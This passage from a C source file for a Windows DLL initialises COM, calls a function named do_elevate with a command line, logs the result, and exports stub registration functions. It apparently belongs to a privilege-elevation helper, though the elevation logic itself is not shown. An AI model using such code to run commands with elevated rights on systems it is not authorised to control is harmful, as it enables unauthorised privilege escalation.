    if (FAILED(hr) && hr != (HRESULT)0x80010106) { CoUninitialize(); return hr; }
    hr = do_elevate(pszCmdLine);
    log_hr(L"do_elevate_result", hr);
    CoUninitialize();
    return hr;
}

__declspec(dllexport) HRESULT WINAPI DllRegisterServer(void) { return S_OK; }
__declspec(dllexport) HRESULT WINAPI DllUnregisterServer(void) { return S_OK; }

BOOL APIENTRY DllMain(HMODULE hMod, DWORD reason, LPVOID res) { return TRUE; }
